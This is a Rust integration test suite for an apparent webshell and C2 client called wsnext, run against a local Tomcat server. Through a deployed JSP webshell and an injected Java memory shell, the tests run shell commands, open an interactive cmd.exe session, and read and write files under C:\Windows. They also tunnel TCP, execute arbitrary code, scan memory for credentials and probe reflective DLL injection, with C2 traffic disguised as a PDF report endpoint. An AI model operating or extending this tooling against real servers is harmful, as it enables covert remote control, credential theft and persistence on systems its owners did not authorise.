use std::sync::Arc;

use serde_json::{json, Value};
use ws_core::model::{ShellAuth, ShellProfile};
use ws_traffic::find_codec;
use ws_transport::{HttpClientConfig, PlainHttpChannel, RequestChannel};

use ws_runtime::wsnp::WsDriver;
use ws_runtime::{Operation, OperationResult, RuntimeDriver, ShellClient};

fn profile() -> ShellProfile {
    ShellProfile {
        id: "wsnext-live".into(),
        url: "http://127.0.0.1:8080/wsnext_v2.jsp".into(),
        runtime: ws_core::model::RuntimeKind::Java,
        payload: "wsnext".into(),
        cryption: "xor".into(),
        auth: ShellAuth {
            password: "wsnext-bind-key!".into(),
            secret_key: "689d8c242be5f6f0".into(),
            runtime_key: String::new(),
        },
        timeouts: ws_core::model::Timeouts {
            connect_ms: 5000,
            read_ms: 15000,
        },
        ..Default::default()
    }
}

async fn invoke(
    driver: &WsDriver,
    client: &ShellClient,
    module: &str,
    method: &str,
    args: Value,
) -> Value {
    let params_json = json!({"method": method, "args": args}).to_string();
    match driver
        .execute(
            client,
            Operation::ModuleInvoke {
                module: module.to_string(),
                params_json,
            },
        )
        .await
        .unwrap()
    {
        OperationResult::Json { json } => serde_json::from_str(&json).unwrap(),
        other => panic!("unexpected result for {module}.{method}: {other:?}"),
    }
}

#[tokio::test]
#[ignore = "requires local Tomcat with deployed wsnext_v2.jsp"]
async fn wsnext_v2_live_tomcat() {
    let profile = profile();
    let codec = find_codec("xor").expect("xor codec");
    let channel: Arc<dyn RequestChannel> =
        Arc::new(PlainHttpChannel::new(HttpClientConfig::from_profile(&profile)).unwrap());
    let client = ShellClient::new(profile, codec, channel);
    let driver = WsDriver::new();

    let info = driver
        .execute(&client, Operation::Info)
        .await
        .expect("info");
    println!("INFO: {info:?}");
    assert!(matches!(info, OperationResult::Basic(_)));

    let cmd = driver
        .execute(
            &client,
            Operation::Cmd {
                command: "echo wsnext-live-ok".into(),
            },
        )
        .await
        .expect("cmd");
    println!("CMD: {cmd:?}");
    match cmd {
        OperationResult::Cmd { stdout, .. } => assert!(stdout.contains("wsnext-live-ok")),
        other => panic!("unexpected cmd result: {other:?}"),
    }

    let list = driver
        .execute(
            &client,
            Operation::FileList {
                path: "C:\\Windows".into(),
            },
        )
        .await
        .expect("file list");
    match &list {
        OperationResult::Files(entries) => {
            println!("FILES: {} entries", entries.len());
            assert!(!entries.is_empty());
        }
        other => panic!("unexpected file list: {other:?}"),
    }

    let tmp = "C:\\Windows\\Temp\\wsnext_live_test.txt";
    let data_b64 = ws_core::encoding::b64_encode(b"wsnext-file-ok");
    driver
        .execute(
            &client,
            Operation::FileWrite {
                path: tmp.into(),
                data_b64: data_b64.clone(),
            },
        )
        .await
        .expect("file write");
    let read = driver
        .execute(&client, Operation::FileRead { path: tmp.into() })
        .await
        .expect("file read");
    match read {
        OperationResult::FileData { data_b64: got } => assert_eq!(got, data_b64),
        other => panic!("unexpected file read: {other:?}"),
    }
    driver
        .execute(&client, Operation::FileDelete { path: tmp.into() })
        .await
        .expect("file delete");

    let shell = invoke(
        &driver,
        &client,
        "interactive_shell",
        "start",
        json!({"program": "cmd.exe"}),
    )
    .await;
    println!("SHELL START: {shell}");
    assert_eq!(shell["success"].as_bool(), Some(true));
    let sid = shell["sessionId"].as_str().unwrap().to_string();
    let sub = invoke(
        &driver,
        &client,
        "interactive_shell",
        "submitLine",
        json!({"sessionId": sid, "line": "echo wsnext-term-ok"}),
    )
    .await;
    println!("SHELL SUBMIT: {sub}");
    let mut cursor = 0i64;
    let mut collected = String::new();
    for _ in 0..20 {
        tokio::time::sleep(std::time::Duration::from_millis(150)).await;
        let poll = invoke(
            &driver,
            &client,
            "interactive_shell",
            "poll",
            json!({"sessionId": sid, "cursor": cursor}),
        )
        .await;
        cursor = poll["cursor"].as_i64().unwrap_or(cursor);
        if let Some(b64) = poll["outputBase64"].as_str() {
            let bytes = ws_core::encoding::b64_decode(b64).unwrap_or_default();
            collected.push_str(&String::from_utf8_lossy(&bytes));
        }
        if collected.contains("wsnext-term-ok") {
            break;
        }
    }
    println!("SHELL OUTPUT: {collected:?}");
    assert!(collected.contains("wsnext-term-ok"));
    let _ = invoke(
        &driver,
        &client,
        "interactive_shell",
        "stop",
        json!({"sessionId": sid}),
    )
    .await;

    let tcp = invoke(
        &driver,
        &client,
        "tcp_proxy",
        "connect",
        json!({"host": "127.0.0.1", "port": 8080, "timeout": 3000}),
    )
    .await;
    println!("TCP CONNECT: {tcp}");
    assert_eq!(tcp["success"].as_bool(), Some(true));
    let cid = tcp["channelId"].as_str().unwrap();
    let _ = invoke(
        &driver,
        &client,
        "tcp_proxy",
        "close",
        json!({"channelId": cid}),
    )
    .await;

    let zip_dir = "C:\\Windows\\Temp\\wsnext_zip_src";
    let zip_path = "C:\\Windows\\Temp\\wsnext_zip_test.zip";
    let extract_dir = "C:\\Windows\\Temp\\wsnext_zip_out";
    let _ = invoke(
        &driver,
        &client,
        "filemanager",
        "mkdir",
        json!({"path": zip_dir}),
    )
    .await;
    let _ = invoke(
        &driver,
        &client,
        "filemanager",
        "write",
        json!({"path": format!("{zip_dir}\\a.txt"), "data": ws_core::encoding::b64_encode(b"zip-data"), "base64": true}),
    )
    .await;
    let zcmp = invoke(
        &driver,
        &client,
        "zip_compress",
        "handle",
        json!({"sourcePath": zip_dir, "archivePath": zip_path, "compressionLevel": 6}),
    )
    .await;
    println!("ZIP COMPRESS: {zcmp}");
    let zlist = invoke(
        &driver,
        &client,
        "zip_list",
        "handle",
        json!({"path": zip_path}),
    )
    .await;
    println!("ZIP LIST: {zlist}");
    assert!(zlist["entries"]
        .as_array()
        .map(|a| !a.is_empty())
        .unwrap_or(false));
    let zext = invoke(
        &driver,
        &client,
        "zip_extract",
        "handle",
        json!({"archivePath": zip_path, "destPath": extract_dir}),
    )
    .await;
    println!("ZIP EXTRACT: {zext}");
    let _ = invoke(
        &driver,
        &client,
        "filemanager",
        "delete",
        json!({"path": zip_dir}),
    )
    .await;
    let _ = invoke(
        &driver,
        &client,
        "filemanager",
        "delete",
        json!({"path": zip_path}),
    )
    .await;
    let _ = invoke(
        &driver,
        &client,
        "filemanager",
        "delete",
        json!({"path": extract_dir}),
    )
    .await;

    let js = invoke(
        &driver,
        &client,
        "coderunner",
        "run",
        json!({"language": "js", "code": "6*7"}),
    )
    .await;
    println!("CODERUNNER: {js}");
    assert_eq!(js["result"].as_str(), Some("42"));

    let db = invoke(
        &driver,
        &client,
        "database",
        "handle",
        json!({"action": "query", "sql": "select 1", "connection": {"type": "sqlite", "database": ":memory:"}}),
    )
    .await;
    println!("DATABASE: {db}");

    let jps = invoke(&driver, &client, "jvm_process", "list", json!({})).await;
    println!(
        "JVM_PROCESS: {}",
        jps.to_string().chars().take(200).collect::<String>()
    );
    assert_eq!(jps["success"].as_bool(), Some(true));

    let _ = invoke(&driver, &client, "info", "props", json!({})).await;

    // Local H2 database end-to-end (driver jar shipped by WsDriver on demand).
    let h2_conn =
        json!({"driver": "h2", "database": "mem:wsnext_live", "username": "sa", "password": ""});
    let create = invoke(
        &driver,
        &client,
        "database",
        "execute",
        json!({"connection": h2_conn, "sql": "CREATE TABLE IF NOT EXISTS t_live(id INT PRIMARY KEY, name VARCHAR(64))"}),
    )
    .await;
    println!("DB CREATE: {create}");
    assert_eq!(create["success"].as_bool(), Some(true));
    let ins = invoke(
        &driver,
        &client,
        "database",
        "execute",
        json!({"connection": h2_conn, "sql": "MERGE INTO t_live KEY(id) VALUES(1, 'wsnext-db-ok')"}),
    )
    .await;
    println!("DB INSERT: {ins}");
    assert_eq!(ins["success"].as_bool(), Some(true));
    let sel = invoke(
        &driver,
        &client,
        "database",
        "query",
        json!({"connection": h2_conn, "sql": "SELECT id, name FROM t_live"}),
    )
    .await;
    println!("DB SELECT: {sel}");
    assert_eq!(sel["success"].as_bool(), Some(true));
    assert_eq!(sel["rows"][0][1].as_str(), Some("wsnext-db-ok"));
    let dbs = invoke(
        &driver,
        &client,
        "database",
        "databases",
        json!({"connection": h2_conn}),
    )
    .await;
    println!(
        "DB DATABASES: {}",
        dbs.to_string().chars().take(160).collect::<String>()
    );
    let tables = invoke(
        &driver,
        &client,
        "database",
        "tables",
        json!({"connection": h2_conn}),
    )
    .await;
    println!("DB TABLES: {tables}");
    let drivers = invoke(&driver, &client, "database", "drivers", json!({})).await;
    println!(
        "DB DRIVERS: {}",
        drivers.to_string().chars().take(200).collect::<String>()
    );
    assert!(drivers["count"].as_i64().unwrap_or(0) >= 1);

    // Memory credential scan module.
    let msp = invoke(
        &driver,
        &client,
        "memoryspider",
        "scan",
        json!({"mode": "fast"}),
    )
    .await;
    println!(
        "MEMORYSPIDER: {}",
        msp.to_string().chars().take(200).collect::<String>()
    );
    assert!(
        msp["categories"].is_array() || msp["strings"].is_array() || msp["totalFound"].is_number()
    );

    let refl = invoke(&driver, &client, "reflective_dll_x64", "inject", json!({})).await;
    println!(
        "REFLECTIVE PROBE: {}",
        refl.to_string().chars().take(300).collect::<String>()
    );
    assert!(refl.is_object());

    println!("ALL WSNEXT V2 LIVE TESTS PASSED");
}

#[tokio::test]
#[ignore = "requires local Tomcat with a generated Java memshell injected"]
async fn wsnext_profile_memshell_live_tomcat() {
    let url = std::env::var("WSNET_MEMSHELL_URL")
        .unwrap_or_else(|_| "http://127.0.0.1:8080/api/report/export/pdf".into());
    let profile_path = std::env::var("WSNET_MEMSHELL_PROFILE")
        .unwrap_or_else(|_| "assets/profiles/business/biz_report_pdf.yaml".into());
    let yaml = std::fs::read_to_string(&profile_path).expect("read profile yaml");
    let c2 = Arc::new(ws_traffic::C2Profile::parse("live", &yaml).expect("parse profile"));
    let shell = ShellProfile {
        id: "memshell-live".into(),
        url: url.clone(),
        runtime: ws_core::model::RuntimeKind::Java,
        payload: "wsnext".into(),
        cryption: "xor".into(),
        auth: ShellAuth {
            password: "any".into(),
            secret_key: "any".into(),
            runtime_key: String::new(),
        },
        timeouts: ws_core::model::Timeouts {
            connect_ms: 5000,
            read_ms: 15000,
        },
        ..Default::default()
    };
    let codec: Arc<dyn ws_traffic::TrafficCodec> =
        Arc::new(ws_traffic::ProfileCodec::new(c2.clone()));
    let cfg = HttpClientConfig::from_profile(&shell);
    let headers = shell.default_request_headers();
    let channel: Arc<dyn RequestChannel> = Arc::new(
        ws_transport::ProfileChannel::new_with_bind_key(
            c2,
            url,
            cfg,
            headers,
            &shell.auth.password,
        )
        .expect("channel"),
    );
    let client = ShellClient::new(shell, codec, channel);
    let driver = WsDriver::new();

    let info = driver
        .execute(&client, Operation::Info)
        .await
        .expect("info");
    println!("MEMSHELL INFO: {info:?}");
    assert!(matches!(info, OperationResult::Basic(_)));

    let cmd = driver
        .execute(
            &client,
            Operation::Cmd {
                command: "echo memshell-live-ok".into(),
            },
        )
        .await
        .expect("cmd");
    println!("MEMSHELL CMD: {cmd:?}");
    match cmd {
        OperationResult::Cmd { stdout, .. } => {
            assert!(stdout.contains("memshell-live-ok"), "stdout={stdout:?}")
        }
        other => panic!("unexpected cmd result: {other:?}"),
    }
}
